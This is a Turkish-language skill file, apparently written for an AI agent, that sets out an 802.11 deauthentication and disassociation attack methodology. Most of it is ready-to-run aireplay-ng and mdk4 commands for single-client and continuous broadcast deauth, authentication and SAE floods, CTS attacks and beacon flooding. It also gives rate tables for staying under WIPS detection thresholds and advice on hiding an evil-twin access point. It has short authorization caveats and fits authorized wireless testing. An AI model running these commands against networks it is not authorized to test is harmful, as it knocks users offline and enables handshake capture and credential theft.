---
name: offensive-deauth-disassoc
description: "802.11 ağlarına yönelik yetkilendirme iptali (deauthentication) ve ilişki kesme (disassociation) saldırı metodolojisi — el sıkışma yakalamak için tekil istemci deauth, DoS amaçlı yayın (broadcast) deauth (yetki dahilinde), 802.11w (PMF) korumasını aşan eylem çerçevesi (action-frame) saldırıları, işaretçi taşması (beacon flooding), mdk4 / aireplay-ng araçları ve hız sınırı / PMF uyumlu operasyon. İstemciyi yeniden bağlanmaya zorlamak (handshake yakalama, evil-twin dolaşımı), hedefli DoS testleri veya PMF güvenlik durumunu denetlemek için kullanılır."
---

# Yetkilendirme İptali ve İlişki Kesme (Deauth / Disassoc) Saldırıları

En yaygın 802.11 yönetim çerçevesi (management frame) saldırısıdır: Erişim Noktası (AP) kimliğine bürünerek sahte bir yetkilendirme iptali (deauthentication) veya ilişki kesme (disassociation) çerçevesi gönderildiğinde, istemci ağdan kopar. Modern PMF (802.11w), bu çerçeveleri kriptografik olarak doğrular; ancak birçok tüketici ve kurumsal ağda PMF zorunlu tutulmamaktadır.

## Hızlı İş Akışı

1. Hedef istemciyi ve AP'yi (BSSID, kanal) belirleyin
2. Deauth kapsamını seçin: tek istemci (sessiz) veya genel yayın / broadcast (gürültülü, DoS)
3. PMF durumunu doğrulayın — zorunlu ise klasik deauth başarısız olur; action-frame tekniklerine geçin
4. Deauth paketlerini uygun hız ve sıklıkta gönderin

---

## Tek İstemci Deauth (Önerilen)

El sıkışma (handshake) yakalamayı zorlamak, istemciyi sahte ikize (evil twin) yönlendirmek veya yeniden bağlanma davranışını test etmek için kullanılır:

```bash
sudo aireplay-ng --deauth 5 \
  -a AA:BB:CC:DD:EE:FF \    # AP BSSID
  -c 11:22:33:44:55:66 \    # istemci MAC adresi
  wlan0mon
```

- `--deauth 5` parametresi 5 deauth paketi gönderir (10 çerçeve — 5'i AP'ye, 5'i istemciye). Genellikle 3–10 paket yeterlidir.
- Tek seferde 30'dan fazla paket göndermek gereksiz yere gürültü oluşturur.

## Genel Yayın (Broadcast) Deauth (DoS, Dikkatle Kullanılmalı)

```bash
# Tek AP, tüm bağlı istemciler
sudo aireplay-ng --deauth 0 -a AA:BB:CC:DD:EE:FF wlan0mon
# --deauth 0 = kesintisiz sürekli gönderim

# Bir listedeki birden fazla AP için
sudo mdk4 wlan0mon d -B target_bssids.txt -c 1,6,11
```

Yalnızca açık yetkilendirme ile uygulanmalıdır. Sürekli genel yayın deauth saldırısı net bir DoS göstergesidir ve çoğu Kablosuz Saldırı Önleme Sistemi (WIPS) tarafından saniyeler içinde tespit edilir.

## PMF (802.11w) Durum Farkındalığı

PMF, deauth/disassoc çerçevelerini kriptografik olarak doğrular. Durum, beacon RSN yeteneklerinde görülebilir:

```bash
sudo airodump-ng wlan0mon -c <ch> --bssid <BSSID>
# PMF sütunu: Required / Capable / Off
```

| PMF Durumu | Deauth Etkisi |
|---|---|
| Off (Kapalı) | Klasik deauth başarılı olur |
| Capable (Destekli / İsteğe Bağlı) | PMF desteği olmayan istemcilerde çalışır, PMF açık istemcilerde başarısız olur |
| Required (Zorunlu) | Klasik deauth yok sayılır — eylem çerçevesi (action-frame) saldırıları denenmelidir |

## PMF'e Karşı Eylem Çerçevesi (Action-Frame) Saldırıları

PMF deauth/disassoc çerçevelerini korur ancak tüm eylem çerçevelerini korumayabilir. Belirli eylem türleri istismar edilebilir durumda kalır:

```bash
# mdk4 çoklu saldırı araçları
sudo mdk4 wlan0mon a -a <BSSID>     # kimlik doğrulama taşması: auth çerçeveleri boğulur, AP istemcilerin bağlantısını keser
sudo mdk4 wlan0mon m -t <BSSID>     # CTS çerçeve saldırısı — sanal taşıyıcı algısını suistimal eder
sudo mdk4 wlan0mon w -t <BSSID>     # WPA-Enterprise: SAE kimlik doğrulama taşması
```

IEEE 802.11 şartnamesinde "korumasız kalabilir" olarak işaretlenen eylem çerçeveleri arasında bazı block-ack ve kanal değiştirme duyuruları bulunur — yonga setine özgü uygulama açıkları bulunabilir.

## İşaretçi Taşması (Beacon Flooding)

Sahte işaretçi (beacon) çerçeveleri göndererek istemcileri ve WIPS sistemlerini yanıltma:

```bash
sudo mdk4 wlan0mon b -f beacon_essids.txt -c 6 -s 100
# Dosyadaki ESSID'ler için saniyede 100 sahte beacon yayını yapar
```

Kullanım alanları:
- Sahte ikiz (evil twin) AP'yi gürültünün içine gizleme
- İstemcilerin dolaşım (roaming) mantığını stres testine tabi tutma
- WIPS yönetim panellerini binlerce sahte AP ile meşgul etme

## Hız Ayarı ve Savunma Tespiti

| Paket Hızı | Savunma Tarafındaki İz |
|---|---|
| 3–10 deauth, tek istemci | Genellikle dolaşım veya RF paraziti olarak yorumlanır |
| Tek kaynaktan >30 deauth/sn | WIPS alarm kuralları tetiklenir |
| Sürekli broadcast deauth | Net DoS — dakikalar içinde yüksek öncelikli bildirim üretir |
| Beacon taşması >50/sn | WIPS panellerini doygunluğa ulaştırır |

## Doğrulama Kontrol Listesi

```bash
# 1. Keşif — hedef başına PMF durumunu not edin
sudo airodump-ng wlan0mon -c <ch> --bssid <BSSID>

# 2. Handshake yakalamak için tek istemciye deauth uygulayın
sudo aireplay-ng --deauth 3 -a <BSSID> -c <client> wlan0mon

# 3. PMF engelliyorsa: eylem çerçevesi saldırılarını test edin
sudo mdk4 wlan0mon a -a <BSSID>

# 4. Yetkili DoS senaryosu
sudo aireplay-ng --deauth 0 -a <BSSID> wlan0mon
```

## Raporlama

Her test için şunları belgeleyin:
- Hedef BSSID + ESSID + PMF durumu
- Paket patlama boyutu ve süresi
- Gözlemlenen etki (istemci yeniden bağlandı mı? handshake yakalandı mı? DoS oluştu mu?)
- Savunma ekiplerinin yakalayabileceği telemetri izleri

---

## Temel Referanslar

- aireplay-ng dokümantasyonu
- mdk4: github.com/aircrack-ng/mdk4
- IEEE 802.11w-2009 (PMF şartnamesi, 802.11-2020 standardına dahil edilmiştir)
- Kaynak: https://github.com/SnailSploit/offensive-checklist/blob/main/wireless.md
